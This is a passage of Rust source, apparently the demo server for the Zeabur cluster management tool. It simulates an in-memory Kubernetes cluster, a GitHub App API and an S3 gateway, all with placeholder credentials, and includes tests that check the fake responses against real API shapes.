            );
            let status = build.status.get_or_insert_default();
            status.source.revision = Some(digest.clone());
            status.last_successful_run = Some(SuccessfulRun {
                name: run.metadata.name.clone().unwrap_or_default(),
                revision: Some(digest.clone()),
                image: Some(image),
                exposed_ports: Vec::new(),
            });
            let condition = |kind, reason: ConditionReason| Condition {
                kind,
                status: ConditionStatus::True,
                reason: reason.to_string(),
                message: String::new(),
                last_transition_time: now,
                observed_generation: None,
            };
            status.conditions = vec![
                condition(ConditionType::SourceReady, ConditionReason::Archive),
                condition(ConditionType::Ready, ConditionReason::Succeeded),
            ];
            *object = from_typed(build);
        }
    }
}

fn mount_web_files(state: &mut State) {
    let Some(shop) = state.objects.get_mut("shop") else {
        return;
    };
    let Some(template) = shop
        .deployments
        .iter()
        .find(|d| d.metadata.name.as_deref() == Some("web"))
        .and_then(|d| d.spec.as_ref()?.template.spec.as_ref())
    else {
        return;
    };
    let Some(web) = template.containers.iter().find(|c| c.name == "web") else {
        return;
    };
    for pod in &mut shop.pods {
        let Some(name) = pod
            .metadata
            .name
            .as_deref()
            .filter(|name| name.starts_with("web-7c9d8-"))
        else {
            continue;
        };
        let Some(spec) = pod.spec.as_mut() else {
            continue;
        };
        let Some(container) = spec.containers.iter_mut().find(|c| c.name == "web") else {
            continue;
        };
        if container.volume_mounts == web.volume_mounts {
            continue;
        }
        container.volume_mounts.clone_from(&web.volume_mounts);
        spec.volumes.clone_from(&template.volumes);
        let key = format!("shop/{name}");
        let Some(mut files) = pod_files().remove(&key) else {
            continue;
        };
        for mount in web
            .volume_mounts
            .iter()
            .flatten()
            .filter(|m| m.sub_path.as_deref() == Some("file"))
        {
            let text = shop
                .config_maps
                .iter()
                .find(|c| c.metadata.name.as_ref() == Some(&mount.name))
                .and_then(|c| c.data.as_ref()?.get("file"));
            files.file(&mount.mount_path, text.map_or("hidden", String::as_str));
        }
        state.files.insert(key, files);
    }
}

/// Starts what the in-memory cluster leaves waiting: added debug containers and tools pods.
fn kubelet(cluster: MemoryCluster) {
    controller(cluster, 700, |s| {
        mount_web_files(s);
        let now = clock().to_string();
        for objects in s.objects.values_mut() {
            for pod in &mut objects.pods {
                start(pod, &now);
            }
        }
    });
}

fn start(pod: &mut Pod, now: &str) {
    let labels = pod.metadata.labels.as_ref();
    let tools = labels.is_some_and(|l| l.contains_key("zeabur.com/tools"));
    let added: Vec<String> = pod
        .spec
        .as_ref()
        .and_then(|s| s.ephemeral_containers.as_ref())
        .into_iter()
        .flatten()
        .map(|c| c.name.clone())
        .collect();
    let mut status = serde_json::to_value(pod.status.clone().unwrap_or_default())
        .expect("a pod status serialises");
    let status_map = status.as_object_mut().expect("an object");
    let running = json!({"running": {"startedAt": now}});
    let mut changed = false;
    for name in added {
        let list = status_map
            .entry("ephemeralContainerStatuses")
            .or_insert_with(|| json!([]))
            .as_array_mut()
            .expect("a list");
        if !list
            .iter()
            .any(|c| c.get("name").and_then(Value::as_str) == Some(name.as_str()))
        {
            list.push(
                json!({"name": name, "image": "busybox", "imageID": "", "ready": false,
                "restartCount": 0, "state": running}),
            );
            changed = true;
        }
    }
    let phase = status_map.get("phase").and_then(Value::as_str);
    if tools && phase != Some("Running") {
        status_map.insert("phase".to_owned(), json!("Running"));
        status_map.insert("startTime".to_owned(), json!(now));
        status_map.insert(
            "containerStatuses".to_owned(),
            json!([{"name": "tools", "image": "tools", "imageID": "", "ready": true,
                "restartCount": 0, "state": running}]),
        );
        changed = true;
    }
    if changed {
        pod.status = Some(from(status));
    }
}

/// The demo's GitHub App: its key, and the installations of `ZEABUR_DEMO_GITHUB`.
struct FakeGitHub {
    pem: String,
    /// GitHub lists the installations; otherwise the App is installed nowhere.
    installed: bool,
}

const DEMO_CLIENT_ID: &str = "Iv23lidemo";

fn demo_installations() -> Value {
    json!([
        {"id": 4242, "account": {"login": "acme", "type": "Organization"},
         "repository_selection": "selected",
         "html_url": "https://github.com/organizations/acme/settings/installations/4242"},
        {"id": 7070, "account": {"login": "bob", "type": "User"},
         "repository_selection": "all",
         "html_url": "https://github.com/settings/installations/7070"},
    ])
}

fn demo_repositories(installation: &str) -> Value {
    let names: &[(&str, &str, bool)] = if installation == "4242" {
        &[
            ("acme/shop-web", "main", true),
            ("acme/shop-api", "main", true),
            (
                "acme/storefront-with-a-rather-long-repository-name",
                "trunk",
                true,
            ),
            ("acme/docs", "main", false),
        ]
    } else {
        &[("bob/blog", "main", false)]
    };
    let repositories: Vec<Value> = names
        .iter()
        .map(|(name, branch, private)| {
            json!({"full_name": name, "default_branch": branch, "private": private})
        })
        .collect();
    json!({"total_count": repositories.len(), "repositories": repositories})
}

/// The files of the demo's public repositories as GitHub's REST API lists them: `acme/web` has a
/// `Dockerfile`, `acme/docs` has none, and any other repository is not found.
fn repository_files() -> axum::Router {
    use axum::extract::Path;
    use axum::http::StatusCode;
    use axum::routing::get;
    use axum::{Json, Router};
    use base64::Engine as _;

    let content = base64::engine::general_purpose::STANDARD.encode("FROM nginx\nEXPOSE 3000\n");
    Router::new()
        .route(
            "/repos/acme/{repository}/contents",
            get(async |Path(repository): Path<String>| {
                let file = match repository.as_str() {
                    "web" => "Dockerfile",
                    "docs" => "package.json",
                    _ => return (StatusCode::NOT_FOUND, Json(json!({"message": "Not Found"}))),
                };
                (
                    StatusCode::OK,
                    Json(json!([{"name": file, "type": "file"}])),
                )
            }),
        )
        .route(
            "/repos/acme/web/contents/Dockerfile",
            get(async move || Json(json!({"content": content}))),
        )
}

/// Serves `router` at the URL it answers with, on a port of its own.
async fn served(router: axum::Router) -> std::io::Result<String> {
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await?;
    let url = format!("http://{}", listener.local_addr()?);
    tokio::spawn(async move { axum::serve(listener, router).await });
    Ok(url)
}

/// GitHub's web pages and REST API as far as Zeabur uses them, at `http://127.0.0.1:<port>`.
/// Nothing checks the App's JWT.
async fn fake_github(installed: bool) -> std::io::Result<(String, Arc<FakeGitHub>)> {
    use aws_lc_rs::encoding::AsDer as _;
    use aws_lc_rs::rsa::{KeyPair, KeySize};
    use axum::extract::{Path, RawQuery, State as Shared};
    use axum::http::StatusCode;
    use axum::response::Html;
    use axum::routing::{get, post};
    use axum::{Json, Router};
    use base64::Engine as _;

    let key = KeyPair::generate(KeySize::Rsa2048).map_err(std::io::Error::other)?;
    let der = base64::engine::general_purpose::STANDARD
        .encode(key.as_der().map_err(std::io::Error::other)?.as_ref());
    let fake = Arc::new(FakeGitHub {
        pem: format!("-----BEGIN PRIVATE KEY-----\n{der}\n-----END PRIVATE KEY-----\n"),
        installed,
    });
    let router = Router::new()
        // GitHub's confirmation page: a link back with a code. A redirect would break the form's
        // `form-action`, which GitHub does not do either.
        .route(
            "/settings/apps/new",
            post(async |RawQuery(query): RawQuery, body: String| {
                let field = |text: &str, name: &str| {
                    form_urlencoded::parse(text.as_bytes())
                        .find(|(k, _)| k == name)
                        .map_or_default(|(_, v)| v.into_owned())
                };
                let manifest: Value =
                    serde_json::from_str(&field(&body, "manifest")).unwrap_or_default();
                let back = manifest
                    .get("redirect_url")
                    .and_then(Value::as_str)
                    .unwrap_or("/");
                let state = field(&query.unwrap_or_default(), "state");
                let query = form_urlencoded::Serializer::new(String::new())
                    .append_pair("code", "demo-code")
                    .append_pair("state", &state)
                    .finish();
                let name = manifest
                    .get("name")
                    .and_then(Value::as_str)
                    .unwrap_or_default()
                    .replace('&', "&amp;")
                    .replace('<', "&lt;");
                let link = format!("{back}?{query}")
                    .replace('&', "&amp;")
                    .replace('"', "&quot;");
                Html(format!(
                    "<!doctype html><title>GitHub (demo)</title><p>Create GitHub App \
                     <b>{name}</b> for acme?</p><p><a href=\"{link}\">Create GitHub App</a></p>"
                ))
            }),
        )
        .route(
            "/app-manifests/{code}/conversions",
            post(async |Shared(fake): Shared<Arc<FakeGitHub>>| {
                (
                    StatusCode::CREATED,
                    Json(
                        json!({"id": 1001, "slug": "zeabur-demo", "client_id": DEMO_CLIENT_ID,
                                "pem": fake.pem, "webhook_secret": null,
                                "html_url": "https://github.com/apps/zeabur-demo",
                                "owner": {"login": "acme", "type": "Organization"}}),
                    ),
                )
            }),
        )
        .route(
            "/app/installations",
            get(async |Shared(fake): Shared<Arc<FakeGitHub>>| {
                Json(if fake.installed {
                    demo_installations()
                } else {
                    json!([])
                })
            }),
        )
        .route(
            "/app/installations/{id}",
            get(async |Path(id): Path<i64>| {
                demo_installations()
                    .as_array()
                    .and_then(|all| all.iter().find(|i| i["id"] == id).cloned())
                    .map_or_else(
                        || (StatusCode::NOT_FOUND, Json(json!({"message": "Not Found"}))),
                        |i| (StatusCode::OK, Json(i)),
                    )
            }),
        )
        .route(
            "/app/installations/{id}/access_tokens",
            post(async |Path(id): Path<String>| {
                (
                    StatusCode::CREATED,
                    Json(json!({"token": format!("ghs_demo_{id}")})),
                )
            }),
        )
        .route(
            "/installation/repositories",
            get(async |headers: axum::http::HeaderMap| {
                let token = headers
                    .get("authorization")
                    .and_then(|v| v.to_str().ok())
                    .unwrap_or_default();
                Json(demo_repositories(
                    token.trim_start_matches("Bearer ghs_demo_"),
                ))
            }),
        )
        .with_state(Arc::clone(&fake))
        .merge(repository_files());
    Ok((served(router).await?, fake))
}

/// Zeabur Builder's namespace, empty for the manifest flow.
fn builder_system(s: &mut State) {
    s.namespaces
        .push(from(json!({"metadata": {"name": "builder-system"}})));
}

/// Zeabur Builder's namespace with the App of [`fake_github`] in it and, when GitHub lists its
/// installations, `acme` granted as in `grant`.
fn github_app(s: &mut State, fake: &FakeGitHub, grant: &str) {
    let namespace = "builder-system";
    builder_system(s);
    let grants = from(json!({
        "metadata": {"name": "github-app-installations", "namespace": namespace,
                     "resourceVersion": "3"},
        "data": {"4242": grant}
    }));
    s.objects.insert(
        namespace.to_owned(),
        NamespaceObjects {
            namespace: namespace.to_owned(),
            config_maps: if fake.installed {
                vec![grants]
            } else {
                Vec::new()
            },
            secrets: vec![SecretSummary {
                secret: from(json!({
                    "metadata": {"name": "github-app", "namespace": namespace,
                                 "resourceVersion": "2",
                                 "annotations": {
                                     "builder.zeabur.com/github-app":
                                         "https://github.com/apps/zeabur-demo"}},
                    "type": "Opaque"
                })),
                key_count: 3,
            }],
            ..NamespaceObjects::default()
        },
    );
    s.secret_values.insert(
        format!("{namespace}/github-app"),
        [
            ("app-id", "1001"),
            ("client-id", DEMO_CLIENT_ID),
            ("private-key", fake.pem.as_str()),
        ]
        .into_iter()
        .map(|(k, v)| (k.to_owned(), v.as_bytes().to_vec()))
        .collect(),
    );
    if !fake.installed {
        return;
    }
    let repositories: Vec<Value> = demo_repositories("4242")
        .get("repositories")
        .and_then(Value::as_array)
        .map_or_default(|all| {
            all.iter()
                .map(|r| {
                    let field = |name: &str| r.get(name).cloned().unwrap_or_default();
                    json!({"fullName": field("full_name"), "defaultBranch": field("default_branch"),
                           "private": field("private")})
                })
                .collect()
        });
    let granted = json!({"id": 4242, "account": "acme", "repositories": repositories,
                         "refreshedAt": minutes_ago(90)});
    if let Some(shop) = s.objects.get_mut("shop") {
        shop.config_maps.push(from(json!({
            "metadata": {"name": "zeabur-github-app", "namespace": "shop",
                         "labels": {"zeabur.com/github-app": "true"}, "resourceVersion": "4"},
            "data": {"4242": granted.to_string()}
        })));
    }
}

/// A member with a role in `projects` (comma-separated) only: every other namespace's objects are
/// refused, and so is creating a namespace.
fn member(state: &mut State, projects: &str) {
    let allowed: Vec<&str> = projects.split(',').collect();
    let refused: Vec<String> = state
        .namespaces
        .iter()
        .filter_map(|n| n.metadata.name.clone())
        .filter(|n| !allowed.contains(&n.as_str()))
        .collect();
    state.forbidden_namespaces.extend(refused);
    let cluster_wide = [
        "create namespaces",
        "create clusterbuilders",
        "patch clusterbuilders",
        "delete clusterbuilders",
    ];
    state.refused_rights.extend(cluster_wide.map(str::to_owned));
}

#[tokio::main]
#[expect(
    clippy::print_stdout,
    reason = "scripts/shots reads the address from the first line"
)]
async fn main() -> std::io::Result<()> {
    let mut state = state();
    object_storage(&mut state, fake_s3().await?);
    autoscalers(&mut state);
    scans(&mut state);
    alerts(&mut state);
    scaling(&mut state);
    uptime(&mut state);
    docs_build_pod(&mut state);
    if std::env::var_os("ZEABUR_DEMO_DELETING").is_some() {
        deleting(&mut state);
    }
    let cluster = MemoryCluster::new(state);
    if std::env::var("ZEABUR_DEMO_FORBID")
        .is_ok_and(|list| list.split(',').any(|r| r == "pods/exec"))
    {
        cluster.update(|s| {
            let pods: Vec<String> = s
                .objects
                .iter()
                .flat_map(|(namespace, objects)| {
                    objects.pods.iter().filter_map(move |pod| {
                        Some(format!("{namespace}/{}", pod.metadata.name.as_deref()?))
                    })
                })
                .collect();
            s.exec_refused.extend(pods);
        });
    }
    cluster.update(|s| {
        maintenance(s);
        storage(s);
        s3_destinations(s);
        if let Some(blog) = s.objects.get_mut("blog").filter(|_blog| has_ai()) {
            blog.secrets.push(SecretSummary {
                secret: from(json!({"metadata":{"name":AI_SECRET,"namespace":"blog","resourceVersion":"1","labels":{AI_LABEL:"true"}},"type":"Opaque"})),
                key_count: 1,
            });
        }
        crowdsec(s);
        if std::env::var_os("ZEABUR_DEMO_BUILDER").is_some() {
            builder_install(s);
        }
        // A debug container's patch tests the pod's uid.
        for (namespace, objects) in &mut s.objects {
            for pod in &mut objects.pods {
                let name = pod.metadata.name.clone().unwrap_or_default();
                pod.metadata
                    .uid
                    .get_or_insert_with(|| format!("{namespace}-{name}"));
                ready_condition(pod);
            }
        }
        for node in &mut s.nodes {
            let name = node.metadata.name.clone().unwrap_or_default();
            node.metadata
                .uid
                .get_or_insert_with(|| format!("node-{name}"));
        }
        s.without_shell
            .insert("shop/error-pages-5d4f7-k2m9x".to_owned());
        s.files = pod_files();
        DISKS.get_or_init(|| disks(&mut s.objects));
    });
    if std::env::var("ZEABUR_DEMO_FORBID")
        .is_ok_and(|list| list.split(',').any(|r| r == "namespaces"))
    {
        cluster.update(|s| s.cluster_wide_denied = true);
    }
    if let Ok(projects) = std::env::var("ZEABUR_DEMO_MEMBER") {
        cluster.update(|s| member(s, &projects));
    }
    if std::env::var_os("ZEABUR_DEMO_RKE2").is_some() {
        cluster.update(rke2);
    }
    if let Ok(names) = std::env::var("ZEABUR_DEMO_DOWN") {
        cluster.update(|s| down(s, &names));
    }
    let github = match std::env::var("ZEABUR_DEMO_GITHUB") {
        Ok(mode) => {
            let (url, fake) = fake_github(mode != "uninstalled").await?;
            match mode.as_str() {
                "installed" | "uninstalled" => {
                    cluster.update(|s| github_app(s, &fake, "shop/uid-of-shop"));
                }
                "unsaved" => {
                    cluster.update(|s| github_app(s, &fake, "shop, blog/uid-before, old-shop"));
                }
                _ => cluster.update(builder_system),
            }
            let real = zeabur_api::settings::GitHubSettings::default();
            zeabur_api::settings::GitHubSettings {
                // Only the manifest flow opens GitHub's pages; the repositories are on github.com.
                web_url: if mode == "installed" || mode == "unsaved" {
                    real.web_url
                } else {
                    url.clone()
                },
                api_url: url,
            }
        }
        Err(_) => zeabur_api::settings::GitHubSettings {
            api_url: served(repository_files()).await?,
            ..zeabur_api::settings::GitHubSettings::default()
        },
    };
    controller(cluster.clone(), 500, |s| {
        for db in &mut s.dynamic {
            if db
                .types
                .as_ref()
                .is_some_and(|t| t.kind == "PerconaServerMongoDB")
            {
                let generation = db.metadata.generation.unwrap_or(1);
                set_status(db, "observedGeneration", json!(generation));
            }
        }
    });
    kubelet(cluster.clone());
    let pushed = Pushed::default();
    build_controller(cluster.clone(), Arc::clone(&pushed));
    if !matches!(velero_mode().as_str(), "none" | "location") {
        backup_store(cluster.clone()).await?;
    }
    let tools = std::env::var_os("ZEABUR_DEMO_TOOLS").is_some();
    let cluster: Arc<dyn Cluster> = Arc::new(cluster);
    let terminals = tools.then(|| Arc::clone(&cluster));
    let access = Demo { cluster, tools };
    // Settings are kept in an `zeabur` namespace, as on the in-cluster server.
    let settings = zeabur_api::Settings {
        namespace: Some("zeabur".to_owned()),
        identity: zeabur_api::settings::IdentitySettings {
            issuer: Some("https://identity.example.com".to_owned()),
            project_roles: true,
            ..zeabur_api::settings::IdentitySettings::default()
        },
        domains: if std::env::var_os("ZEABUR_DEMO_NO_DOMAINS").is_some() {
            zeabur_api::settings::DomainSettings::default()
        } else {
            zeabur_api::settings::DomainSettings {
                suffixes: vec!["apps.example.com".to_owned()],
                cluster_issuer: Some("letsencrypt".to_owned()),
            }
        },
        builds: zeabur_api::settings::BuildSettings {
            registry: Some(REGISTRY.to_owned()),
        },
        upload_address: Some(format!("http://{}", fake_registry(pushed).await?)),
        github,
        ..zeabur_api::Settings::default()
    };
    let origin = settings.github.web_origin();
    let images = zeabur_api::images::Inspector::new(Arc::new(Registry::new()), Vec::new());
    let options = zeabur_api::Options {
        settings,
        clock,
        resolver: Arc::new(dns()),
        images: Some(Arc::new(images)),
        sites: Some(Arc::new(FakeSites)),
        service_account: terminals,
        catalog: Some(Arc::new(zeabur_api::cluster::catalog::Fixture::default())),
        own_terminal: own_terminal(),
        ..zeabur_api::Options::local()
    };
    let app = zeabur_api::router_with(Arc::new(access), options).fallback_service(
        zeabur_ui::router_with_form_page(
            zeabur_ui::assets(),
            zeabur_api::cluster::github_app::CONTINUE_PATH,
            origin.as_deref(),
        ),
    );
    let app = app.layer(axum::middleware::from_fn(through_ingress));
    // Another port when 8080 is taken: ZEABUR_DEMO_ADDR=127.0.0.1:8090, or port 0 for any free one.
    let addr = std::env::var("ZEABUR_DEMO_ADDR").unwrap_or_else(|_| "127.0.0.1:8080".to_owned());
    let listener = tokio::net::TcpListener::bind(addr).await?;
    println!("listening on http://{}", listener.local_addr()?);
    axum::serve(listener, app).await
}

/// The person's own terminal, when `ZEABUR_DEMO_OWN_TERMINAL` is set: `app` plays a terminal app,
/// anything else has none.
fn own_terminal() -> Option<OwnTerminal> {
    let app = (std::env::var("ZEABUR_DEMO_OWN_TERMINAL").ok()? == "app")
        .then(|| -> Arc<dyn App> { Arc::new(FakeApp) });
    let kubectl = Kubectl {
        kubeconfig: None,
        context: Some("demo".to_owned()),
        server: None,
    };
    Some(OwnTerminal { kubectl, app })
}

/// Runs nothing and says that it did.
struct FakeApp;

impl App for FakeApp {
    fn kubectl(&self, _args: Vec<String>) -> Output<'_> {
        let said = "Creating debugging pod node-debugger-demo with container debugger on node.";
        Box::pin(std::future::ready(Ok(said.to_owned())))
    }

    fn open(&self, _args: Vec<String>, _beside: Option<Vec<String>>) -> Output<'_, Option<String>> {
        Box::pin(std::future::ready(Ok(None)))
    }
}

/// The keys of lab's `files` store and the way to its gateway, which [`fake_s3`] plays at
/// `gateway`.
fn object_storage(s: &mut State, gateway: std::net::SocketAddr) {
    const POD: &str = "files-s3-7d9f6c5b8-x2k4p";
    s.dynamic.push(from(json!({
        "apiVersion": "discovery.k8s.io/v1", "kind": "EndpointSlice",
        "metadata": {"name": "files-s3-k8w2d", "namespace": "lab",
            "labels": {"kubernetes.io/service-name": "files-s3"}},
        "addressType": "IPv4",
        "ports": [{"name": "s3-http", "port": 8333, "protocol": "TCP"}],
        "endpoints": [{"addresses": ["10.42.0.31"], "conditions": {"ready": true},
            "targetRef": {"kind": "Pod", "name": POD, "namespace": "lab"}}]
    })));
    s.forwards.insert(format!("lab/{POD}:8333"), gateway);
    s.secret_values.insert(
        "lab/files-app".to_owned(),
        BTreeMap::from([
            ("accessKey".to_owned(), b"ZK4Q8N2M7RXW".to_vec()),
            ("secretKey".to_owned(), b"demo-only-secret-key".to_vec()),
        ]),
    );
}

/// A 1×1 PNG, for the avatars a bucket holds.
const PIXEL: &[u8] = &[
    0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A, 0x00, 0x00, 0x00, 0x0D, 0x49, 0x48, 0x44, 0x52,
    0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x01, 0x08, 0x06, 0x00, 0x00, 0x00, 0x1F, 0x15, 0xC4,
    0x89, 0x00, 0x00, 0x00, 0x0D, 0x49, 0x44, 0x41, 0x54, 0x78, 0x9C, 0x63, 0x60, 0x68, 0xD8, 0xF0,
    0x1F, 0x00, 0x05, 0x01, 0x02, 0x80, 0x4F, 0x9C, 0x9C, 0x2B, 0x00, 0x00, 0x00, 0x00, 0x49, 0x45,
    0x4E, 0x44, 0xAE, 0x42, 0x60, 0x82,
];

/// Plays the S3 gateway of lab's `files` store, in memory: listings by folder in pages, reads,
/// writes, copies and deletes. It takes any signature; uploads in parts are not played.
async fn fake_s3() -> std::io::Result<std::net::SocketAddr> {
    use std::fmt::Write as _;
    use std::sync::{Mutex, PoisonError};

    use axum::body::Bytes;
    use axum::extract::{Path, RawQuery, State as Shared};
    use axum::http::{HeaderMap, Method, StatusCode};
    use axum::response::{IntoResponse as _, Response};

    type Objects = Arc<Mutex<BTreeMap<String, (Vec<u8>, &'static str, &'static str)>>>;

    fn escape(text: &str) -> String {
        text.replace('&', "&amp;").replace('<', "&lt;")
    }

    fn list(
        objects: &BTreeMap<String, (Vec<u8>, &str, &str)>,
        bucket: &str,
        query: &BTreeMap<String, String>,
    ) -> String {
        let below = format!("{bucket}/");
        let prefix = query.get("prefix").cloned().unwrap_or_default();
        let after = query.get("continuation-token").cloned().unwrap_or_default();
        let most = query
            .get("max-keys")
            .and_then(|n| n.parse().ok())
            .unwrap_or(1000_usize);
        let mut last = String::new();
        let mut entries = 0_usize;
        let mut more = false;
        let grouped = query.contains_key("delimiter");
        let mut contents = String::new();
        let mut folders = BTreeSet::new();
        for (path, (bytes, _, modified)) in objects.range(format!("{below}{prefix}")..) {
            let Some((key, rest)) = path
                .strip_prefix(&below)
                .and_then(|key| Some((key, key.strip_prefix(&prefix)?)))
            else {
                break;
            };
            let group = rest
                .split_once('/')
                .filter(|_| grouped)
                .map(|(folder, _)| format!("{prefix}{folder}/"));
            let entry = group.as_deref().unwrap_or(key);
            if entry <= after.as_str() || entry == last {
                continue;
            }
            if entries == most {
                more = true;
                break;
            }
            entries += 1;
            entry.clone_into(&mut last);
            match group {
                Some(folder) => {
                    folders.insert(folder);
                }
                None => {
                    let _ignored = write!(
                        contents,
                        "<Contents><Key>{}</Key><Size>{}</Size><LastModified>{modified}</LastModified></Contents>",
                        escape(key),
                        bytes.len()
                    );
                }
            }
        }
        for folder in folders {
            let _ignored = write!(
                contents,
                "<CommonPrefixes><Prefix>{}</Prefix></CommonPrefixes>",
                escape(&folder)
            );
        }
        let token = if more {
            format!(
                "<NextContinuationToken>{}</NextContinuationToken>",
                escape(&last)
            )
        } else {
            String::new()
        };
        format!(
            "<ListBucketResult xmlns=\"http://s3.amazonaws.com/doc/2006-03-01/\">{contents}<IsTruncated>{more}</IsTruncated>{token}</ListBucketResult>"
        )
    }

    #[expect(
        clippy::significant_drop_tightening,
        reason = "the gateway holds its objects for the whole request"
    )]
    async fn gateway(
        Shared(held): Shared<Objects>,
        method: Method,
        Path(path): Path<String>,
        RawQuery(raw): RawQuery,
        headers: HeaderMap,
        body: Bytes,
    ) -> Response {
        let query: BTreeMap<String, String> =
            form_urlencoded::parse(raw.unwrap_or_default().as_bytes())
                .map(|(k, v)| (k.into_owned(), v.into_owned()))
                .collect();
        let (bucket, name) = path.split_once('/').unwrap_or((path.as_str(), ""));
        let key = format!("{bucket}/{name}");
        let mut objects = held.lock().unwrap_or_else(PoisonError::into_inner);
        let missing = || {
            (
                StatusCode::NOT_FOUND,
                "<Error><Code>NoSuchKey</Code></Error>",
            )
                .into_response()
        };
        match (method, name) {
            (Method::GET, "") => list(&objects, bucket, &query).into_response(),
            (Method::POST, "") => {
                let text = String::from_utf8_lossy(&body);
                for part in text.split("<Key>").skip(1) {
                    if let Some((key, _)) = part.split_once("</Key>") {
                        let key = key.replace("&lt;", "<").replace("&amp;", "&");
                        objects.remove(&format!("{bucket}/{key}"));
                    }
                }
                "<DeleteResult></DeleteResult>".into_response()
            }
            (Method::PUT, _) => {
                let copied = headers
                    .get("x-amz-copy-source")
                    .and_then(|v| v.to_str().ok())
                    .map(|source| {
                        form_urlencoded::parse(
                            format!("k={}", source.trim_start_matches('/')).as_bytes(),
                        )
                        .map(|(_, v)| v.into_owned())
                        .collect::<String>()
                    });
                let etag = [("etag", "\"demo\"")];
                let answer = if copied.is_some() {
                    (
                        etag,
                        "<CopyObjectResult><ETag>\"demo\"</ETag></CopyObjectResult>",
                    )
                        .into_response()
                } else {
                    etag.into_response()
                };
                let object = match copied {
                    Some(source) => match objects.get(&source) {
                        Some(object) => object.clone(),
                        None => return missing(),
                    },
                    None => (
                        body.to_vec(),
                        "binary/octet-stream",
                        "2026-10-26T09:00:00.000Z",
                    ),
                };
                objects.insert(key, object);
                answer
            }
            (Method::GET | Method::HEAD, _) => match objects.get(&key) {
                Some((bytes, kind, _)) => (
                    [("content-type", *kind), ("etag", "\"demo\"")],
                    bytes.clone(),
                )
                    .into_response(),
                None => missing(),
            },
            (Method::DELETE, _) => {
                objects.remove(&key);
                StatusCode::NO_CONTENT.into_response()
            }
            _ => StatusCode::NOT_IMPLEMENTED.into_response(),
        }
    }

    let readme = b"# uploads\n\nFiles the storefront keeps: avatars people upload, monthly order exports\nand invoices. The storefront writes them; nothing here is edited by hand.\n";
    let orders = b"order,placed,total\n10421,2026-10-01,42.50\n10422,2026-10-01,18.00\n10423,2026-10-02,96.20\n";
    let mut objects = BTreeMap::from([
        (
            "uploads/README.md".to_owned(),
            (readme.to_vec(), "text/markdown", "2026-09-14T08:12:00.000Z"),
        ),
        (
            "uploads/avatars/".to_owned(),
            (
                Vec::new(),
                "binary/octet-stream",
                "2026-09-14T08:12:00.000Z",
            ),
        ),
        (
            "uploads/avatars/ana.png".to_owned(),
            (PIXEL.to_vec(), "image/png", "2026-10-20T16:40:00.000Z"),
        ),
        (
            "uploads/avatars/ben.png".to_owned(),
            (PIXEL.to_vec(), "image/png", "2026-10-22T11:05:00.000Z"),
        ),
        (
            "uploads/exports/orders-2026-09.csv".to_owned(),
            (orders.repeat(40), "text/csv", "2026-10-01T00:05:00.000Z"),
        ),
        (
            "uploads/exports/orders-2026-10.csv".to_owned(),
            (orders.to_vec(), "text/csv", "2026-10-26T00:05:00.000Z"),
        ),
        (
            "uploads/invoices/2026/INV-1042.pdf".to_owned(),
            (
                [0x25, 0x50, 0x44, 0x46, 0xFF, 0x00].repeat(9000),
                "application/pdf",
                "2026-10-03T10:00:00.000Z",
            ),
        ),
        (
            "uploads/robots.txt".to_owned(),
            (
                b"User-agent: *\nDisallow: /\n".to_vec(),
                "text/plain",
                "2026-09-14T08:12:00.000Z",
            ),
        ),
    ]);
    objects.extend((1..=1340).map(|n| {
        (
            format!("products/{n:04}.png"),
            (PIXEL.to_vec(), "image/png", "2026-10-12T07:30:00.000Z"),
        )
    }));
    let held: Objects = Arc::new(Mutex::new(objects));
    let router = axum::Router::new()
        .route("/{*path}", axum::routing::any(gateway))
        .with_state(held);
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await?;
    let address = listener.local_addr()?;
    tokio::spawn(async move { axum::serve(listener, router).await });
    Ok(address)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn at_noon() -> Timestamp {
        "2026-10-26T12:00:00Z".parse().expect("a time")
    }

    #[test]
    fn the_agent_builder_reads_as_its_definition() {
        let builders =
            zeabur_modules::try_parsed_all(&[agent_builder()]).expect("a ClusterBuilder");
        let agent = zeabur_modules::zeabur_builder::agent_builder(&builders).expect("the agent");
        assert_eq!(agent.provider.as_deref(), Some("anthropic"));
    }

    /// Whether `demo` has only fields and types that `real`, an answer of the real service, has. A
    /// list's items are compared with the first of the real one; the labels of a `metric` are free.
    fn assert_plays(demo: &Value, real: &Value, at: &str) {
        match (demo, real) {
            (Value::Object(demo), Value::Object(real)) => {
                for (name, value) in demo {
                    let at = format!("{at}.{name}");
                    if name == "metric" {
                        assert!(
                            value
                                .as_object()
                                .is_some_and(|labels| labels.values().all(Value::is_string)),
                            "{at}: {value}"
                        );
                        continue;
                    }
                    let real = real.get(name);
                    assert_plays(
                        value,
                        real.unwrap_or_else(|| panic!("{at} is made up")),
                        &at,
                    );
                }
            }
            // A sample: its time and its value.
            (Value::Array(demo), Value::Array(real)) if real.len() == 2 && real[0].is_number() => {
                assert_eq!(demo.len(), 2, "{at}");
                for (demo, real) in demo.iter().zip(real) {
                    assert_plays(demo, real, at);
                }
            }
            (Value::Array(demo), Value::Array(real)) => {
                for value in demo {
                    assert_plays(value, &real[0], &format!("{at}[]"));
                }
            }
            (Value::String(_), Value::String(_))
            | (Value::Number(_), Value::Number(_))
            | (Value::Bool(_), Value::Bool(_))
            | (Value::Null, _) => {}
            _ => panic!("{at} is {demo}, really {real}"),
        }
    }

    /// Sends one request to the server at `address` and reads the answer's body.
    async fn body(address: &str, request: &str, content: &str) -> String {
        use tokio::io::{AsyncReadExt as _, AsyncWriteExt as _};
        let mut stream = tokio::net::TcpStream::connect(address).await.unwrap();
        let length = content.len();
        let request = format!(
            "{request} HTTP/1.0\r\nauthorization: Bearer ghs_demo_4242\r\n\
             content-length: {length}\r\n\r\n{content}"
        );
        stream.write_all(request.as_bytes()).await.unwrap();
        let mut answer = String::new();
        stream.read_to_string(&mut answer).await.unwrap();
        let (head, body) = answer.split_once("\r\n\r\n").unwrap();
        assert!(head.contains(" 20"), "{request}: {head}");
        body.to_owned()
    }

    #[tokio::test]
    async fn the_demo_answers_in_the_shape_of_github() {
        let real: Value = serde_json::from_str(include_str!("demo-upstream/github.json")).unwrap();
        let (url, _app) = fake_github(true).await.unwrap();
        let address = url.trim_start_matches("http://");
        for (request, name) in [
            ("GET /app/installations", "/installations"),
            ("GET /app/installations/4242", "/installations/0"),
            ("POST /app/installations/4242/access_tokens", "/token"),
            ("POST /app-manifests/demo-code/conversions", "/conversion"),
